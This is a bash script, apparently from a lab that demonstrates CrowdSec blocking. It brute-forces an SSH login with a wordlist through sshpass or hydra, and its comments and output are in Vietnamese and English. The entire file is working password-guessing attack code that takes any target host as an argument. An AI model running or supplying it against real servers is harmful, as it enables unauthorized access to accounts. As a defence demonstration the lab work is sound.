#!/usr/bin/env bash
# Brute force SSH. Mật khẩu đúng của "admin" nằm ở dòng 45 của wordlist:
#  - Không có CrowdSec (simulation mode): tìm ra mật khẩu.
#  - Có CrowdSec: IP bị chặn sau vài lần sai, không đi tới được mật khẩu đúng.
#
# Mặc định: sshpass, 4 luồng song song, mỗi mật khẩu thử đúng 1 lần (kết quả ổn định, lặp lại được).
# TOOL=hydra để dùng hydra (lưu ý: hydra nhiều luồng với ssh đôi khi bỏ sót lần thử).
set -u
TARGET=${1:-web1}
LOGIN=${2:-admin}
LIMIT=${3:-120}
WORKERS=${WORKERS:-4}
WORDLIST=/opt/attack/wordlists/passwords.txt
export TARGET LOGIN FOUND=/tmp/bf-found

if [ "${EN:-0}" = 1 ]; then
  echo "[*] $(date +%T) SSH brute force ${LOGIN}@${TARGET} ($(wc -l < "$WORDLIST") passwords, ${WORKERS} threads, up to ${LIMIT}s, tool=${TOOL:-sshpass})"
else
  echo "[*] $(date +%T) SSH brute force ${LOGIN}@${TARGET} ($(wc -l < "$WORDLIST") mật khẩu, ${WORKERS} luồng, tối đa ${LIMIT}s, tool=${TOOL:-sshpass})"
fi

if [ "${TOOL:-sshpass}" = hydra ]; then
  timeout "$LIMIT" hydra -l "$LOGIN" -P "$WORDLIST" -t "$WORKERS" -w 5 -f -I -V "ssh://${TARGET}" 2>&1 \
    | grep -E 'ATTACKING|\[ATTEMPT\]|\[22\]\[ssh\]|could not|ERROR|successfully|completed'
  rc=${PIPESTATUS[0]}
  # timeout chỉ dừng tiến trình cha; tiến trình con của hydra vẫn giữ kết nối -> dọn sạch
  pkill -KILL -x hydra 2>/dev/null || true
  if [ "$rc" = 124 ]; then
    if [ "${EN:-0}" = 1 ]; then echo "[!] $(date +%T) ${LIMIT}s elapsed, not finished (if blocked: packets are DROPped)."
    else echo "[!] $(date +%T) Hết ${LIMIT}s mà chưa xong (nếu đã bị chặn: gói tin bị DROP)."; fi
  fi
  exit 0
fi

rm -f "$FOUND"
nl -ba -w1 -s' ' "$WORDLIST" | timeout "$LIMIT" xargs -P "$WORKERS" -L1 /opt/attack/bf-try.sh
rc=${PIPESTATUS[1]}
# dọn sạch: xargs, sshpass và cả tiến trình ssh con (kết nối treo sẽ gửi lại khi được gỡ chặn)
pkill -KILL -x xargs 2>/dev/null; pkill -KILL -x sshpass 2>/dev/null; pkill -KILL -x ssh 2>/dev/null || true
if [ "${EN:-0}" = 1 ]; then
  if [ -e "$FOUND" ]; then echo "[+] RESULT: ${LOGIN}'s password is '$(cat "$FOUND")'"
  elif [ "$rc" = 124 ]; then echo "[!] $(date +%T) ${LIMIT}s elapsed, password not found."
  else echo "[!] Whole wordlist tried, password not found."; fi
else
  if [ -e "$FOUND" ]; then echo "[+] KẾT QUẢ: mật khẩu của ${LOGIN} là '$(cat "$FOUND")'"
  elif [ "$rc" = 124 ]; then echo "[!] $(date +%T) Hết ${LIMIT}s, không tìm được mật khẩu."
  else echo "[!] Đã thử hết wordlist, không tìm được mật khẩu."; fi
fi
exit 0
